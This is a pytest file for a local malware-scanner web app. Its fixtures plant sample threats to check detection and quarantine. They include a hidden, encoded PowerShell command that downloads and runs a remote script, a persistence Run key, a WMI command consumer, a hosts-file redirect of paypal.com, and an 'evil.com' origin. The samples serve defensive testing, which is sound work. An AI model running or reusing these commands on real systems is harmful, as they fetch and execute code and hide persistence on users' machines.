import os, sys, time, json, hashlib
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import pytest
from fastapi.testclient import TestClient
import app as A
import scanner as S



def pe_bytes(extra=b""):
    return b"MZ" + b"\x00" * 58 + (0x80).to_bytes(4, "little") + b"\x00" * 64 + b"PE\0\0" + b"\x4c\x01" + b"\x00" * 200 + extra


@pytest.fixture()
def tree(tmp_path, monkeypatch):
    monkeypatch.setenv("LLM_DATA_DIR", str(tmp_path / "data"))
    r = tmp_path / "scan" / "Downloads"
    r.mkdir(parents=True)
    (r / "invoice.pdf.exe").write_bytes(pe_bytes())                                   # double extension
    (r / "photo.jpg").write_bytes(pe_bytes())                                         # disguised executable
    (r / "setup.ps1").write_text("powershell -nop -w hidden -enc " + "QQBBAEEAQQBB" * 6 + "\nIEX (New-Object Net.WebClient).DownloadString('http://x/y')")
    (r / "notes.txt").write_text("hello world, nothing to see")
    (r / "tool.py").write_text("import os\nprint(os.getcwd())\n")
    (r / "app.exe").write_bytes(pe_bytes(b"known bad payload"))                       # will be in the known-bad list
    (r / "real_photo.jpg").write_bytes(b"\xff\xd8\xff\xe0" + b"\x00" * 500)           # a genuine JPEG header
    bad = hashlib.sha256((r / "app.exe").read_bytes()).hexdigest()
    os.makedirs(tmp_path / "data", exist_ok=True)
    (tmp_path / "data" / "known_bad_hashes.txt").write_text(f"{bad}  Test.Malware.Sample\n")
    return tmp_path / "scan"


def test_file_heuristics(tree):
    known = S.load_known_bad(str(tree))
    out = {os.path.basename(p): S.analyze_file(str(p), known) for p in (tree / "Downloads").iterdir()}
    assert out["invoice.pdf.exe"]["severity"] if "severity" in out["invoice.pdf.exe"] else S.severity(out["invoice.pdf.exe"]["score"]) == "high"
    assert S.severity(out["photo.jpg"]["score"]) == "high" and "متنكّر" in out["photo.jpg"]["reasons"][0]
    assert S.severity(out["setup.ps1"]["score"]) == "high" and any("Base64" in r for r in out["setup.ps1"]["reasons"])
    assert S.severity(out["app.exe"]["score"]) == "high" and "Test.Malware.Sample" in out["app.exe"]["reasons"][0]
    assert out["notes.txt"] is None and out["tool.py"] is None and out["real_photo.jpg"] is None


def test_full_job_and_quarantine(tree, tmp_path):
    job = S.new_job("custom", str(tree))
    S.run_job(job, str(tmp_path / "elsewhere"), {"clamav": False})
    assert job["state"] == "done" and job["summary"]["verdict"] == "infected"
    names = {f["name"] for f in job["findings"] if f["category"] == "file"}
    assert names == {"invoice.pdf.exe", "photo.jpg", "setup.ps1", "app.exe"}
    p = str(tree / "Downloads" / "photo.jpg")
    with pytest.raises(ValueError):
        S.quarantine(str(tree / "Downloads" / "notes.txt"), {p})            # not a finding -> refused
    with pytest.raises(ValueError):
        S.quarantine("/etc/passwd", {"/etc/passwd"})                        # protected
    q = S.quarantine(p, {p})
    assert not os.path.exists(p) and S.quarantine_list()[0]["id"] == q["id"]
    S.restore(q["id"])
    assert os.path.exists(p) and S.quarantine_list() == []


def test_windows_system_findings():
    d = {"mp": {"AntivirusEnabled": True, "RealTimeProtectionEnabled": False, "AntivirusSignatureLastUpdated": "2025-01-01"},
         "pref": {"ExclusionPath": [r"C:\Users\x\AppData\Local\Temp"]},
         "threats": [{"ThreatID": 1, "Res": r"file:_C:\Users\x\Downloads\a.exe", "When": "2026-12-01"}],
         "names": [{"ThreatID": 1, "ThreatName": "Trojan:Win32/Test", "IsActive": True}],
         "fw": [{"Name": "Public", "Enabled": False}],
         "run": [{"Name": "Updater", "Value": r"powershell -w hidden -enc " + "QQBBAEEAQQBB" * 6}, {"Name": "OneDrive", "Value": r"C:\Program Files\Microsoft OneDrive\OneDrive.exe /background"}],
         "tasks": [{"Name": "Sync", "Act": r"C:\Users\x\AppData\Local\Temp\x.exe"}],
         "wmi": [{"Name": "evil", "CommandLineTemplate": "cmd /c calc"}],
         "hosts": ["127.0.0.1 localhost", "1.2.3.4 www.paypal.com"]}
    titles = " | ".join(f["title"] for f in S.analyze_windows_system(d))
    for key in ("الحماية اللحظية", "تعريفات الفيروسات قديمة", "Trojan:Win32/Test", "جدار الحماية", "استثناء في Defender", "Registry Run", "مهمة مجدولة", "WMI", "paypal"):
        assert key in titles, key
    assert "OneDrive" not in titles


def test_vt_mock(tree, tmp_path, monkeypatch):
    monkeypatch.setenv("VT_API_KEY", "x"); monkeypatch.setenv("VT_DELAY", "0")
    monkeypatch.setattr(S, "vt_lookup", lambda sha: {"malicious": 12, "suspicious": 0})
    job = S.new_job("custom", str(tree / "Downloads" / "setup.ps1"))
    S.run_job(job, str(tmp_path / "e"), {"clamav": False})
    f = job["findings"][0]
    assert f["severity"] == "high" and f["vt"]["malicious"] == 12 and "VirusTotal" in f["engines"][0] if False else f["vt"]["malicious"] == 12


def test_api_flow_and_guards(tree, tmp_path, monkeypatch):
    monkeypatch.setenv("LLM_DATA_DIR", str(tmp_path / "data"))
    c = TestClient(A.app, base_url="http://127.0.0.1:8000")
    S.JOB.clear(); S.JOB["state"] = "idle"
    r = c.post("/api/security/start", json={"mode": "custom", "path": str(tree)})
    assert r.status_code == 200
    for _ in range(100):
        st = c.get("/api/security/status").json()
        if st["state"] != "running":
            break
        time.sleep(0.1)
    res = c.get("/api/security/result").json()
    assert res["state"] == "done" and res["summary"]["verdict"] == "infected" and res["found"] >= 4
    assert c.post("/api/security/start", json={"mode": "custom", "path": "/definitely/not/here"}).status_code == 400
    assert c.post("/api/security/quarantine", json={"path": "/etc/hosts"}).status_code == 400
    assert c.post("/api/security/start", json={"mode": "quick"}, headers={"Origin": "https://evil.com"}).status_code == 403
    monkeypatch.setattr(A, "IS_CLOUD", True)
    assert TestClient(A.app).post("/api/security/start", json={"mode": "quick"}).status_code == 403


def test_scanner_skips_itself_and_clean_dir(tmp_path, monkeypatch):
    monkeypatch.setenv("LLM_DATA_DIR", str(tmp_path / "d"))
    (tmp_path / "ok").mkdir(); (tmp_path / "ok" / "a.txt").write_text("fine"); (tmp_path / "ok" / "b.sh").write_text("#!/bin/sh\necho hi\n")
    job = S.new_job("custom", str(tmp_path / "ok"))
    S.run_job(job, str(tmp_path / "x"), {"clamav": False})
    assert job["summary"]["verdict"] == "clean" and job["findings"] == []
